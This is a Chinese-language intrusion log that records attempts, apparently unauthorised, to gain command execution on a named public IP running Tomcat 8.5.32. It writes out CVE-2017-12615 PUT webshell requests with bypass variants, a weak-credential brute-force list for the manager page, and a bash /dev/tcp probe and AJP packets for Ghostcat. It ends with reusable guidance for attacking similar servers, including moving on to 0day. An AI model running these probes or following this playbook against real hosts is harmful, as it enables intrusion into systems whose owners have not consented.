# Tomcat/8.5.32 @ 39.107.141.153:808 四条 N-day 立足点路线全部证否

## 前置条件
- 出口能直连 CN 资产，或经 CN 记录代理（本例 HTTP_PROXY=127.0.0.1:21100）。
- 验证时间：2026-11-11 07:20-07:45 UTC，工具 curl / bash /dev/tcp / 自写 AJP-over-CONNECT python 客户端。

## 路线①：CVE-2017-12615 PUT 写马 —— 死（readonly 生效）
```http
PUT /testput_bb.txt HTTP/1.1
Host: 39.107.141.153:808
Content-Length: 5

hello
```
变体均试：`/x_bb.jsp/`、`/x_bb.jsp%20`、`/x_bb.jsp::$DATA`
- 判据：全 403 ⇒ readonly=true，PUT 路线死。
- 坑：`OPTIONS /` 会回 `Allow: GET, HEAD, POST, PUT, DELETE, OPTIONS`，是诱饵——Allow 列出 PUT 不等于 PUT 可写，以实际 PUT 响应为准。

## 路线②：manager/html WAR 部署 —— 死（403 valve 前置于认证）
```http
GET /manager/html HTTP/1.1
Host: 39.107.141.153:808
```
无凭据及 7 组弱凭据（admin:admin / tomcat:tomcat / admin:password / admin:tomcat / tomcat:admin / admin:123456 / admin:s3cret）一律：
```
HTTP 403 Access Denied - By default the Manager is only accessible from a browser running on the same machine
```
- 判据：RemoteAddrValve（仅 127.0.0.1）先于 Basic auth 挑战 ⇒ 外部根本到不了认证环节，弱凭据无法验证、WAR 部署路线死。连 401 挑战都收不到时不要继续爆凭据。

## 路线③：/examples 存活 —— 仅信息级
```
GET /examples/servlets/servlet/SessionExample -> 200，页面回显 Session ID: FFD6CB2D524C0039DEDD3C9072D6B505
```
- 判据：SessionExample 只是会话演示，无已知 RCE 链，记录指纹后不必深挖。

## 路线④：AJP 8009 (CVE-2020-1938 Ghostcat) —— 端口对公网关闭
1) 直连发 AJP13 CPING：
```bash
timeout 10 bash -c 'exec 3<>/dev/tcp/39.107.141.153/8009; printf "12340001000a" >&3; cat <&3'
```
结果：两次 timeout (exit 124) ⇒ 端口 DROP/过滤。
2) 经 CN 记录代理 CONNECT 39.107.141.153:8009：回 `200 Connection Established`，但随后发 CPING (`12340001000a`) 与完整 AJP13 ForwardRequest GET / 均**零字节回包**。
- 判据：CONNECT 200 是代理盲回（代理对任意端口都先回 200），必须用真实 AJP 数据判活；CPING 无 CPON (`123400010009`) 回包 = 8009 无 AJP 服务对公网开放。
- 证伪条件：若从 CN 出口连 8009 收到 CPON，则「8009 对外关闭」作废，Ghostcat 路线复活。

## 结论与复用指引
四路线均无命令执行立足点。遇到同版本 Tomcat 暴露在非标端口（如 808）时：
- 先看 `OPTIONS /` 的 Allow 是否诱饵性列出 PUT（列了≠能写）；
- manager 收到 valve 403 页（含 "only accessible from a browser running on the same machine"）即判死，别再爆凭据；
- AJP 探测必须走 CPING 判活，不能信代理的 CONNECT 200；
- 四项全阴 ⇒ 转 0day/应用层或其他入口，不要继续在 Tomcat N-day 上投时间。

## 失败时常见原因
- PUT 收 405 而非 403：说明 readonly 配置不同，PUT 路线要重评。
- manager 收到 401 Basic realm 挑战：valve 未前置，弱凭据爆破有效，走传统 tomcat 凭据路线。
- AJP CPING 有回包但非 `AB` 开头：可能不是 AJP 服务或被 WAF 改写，抓包细看。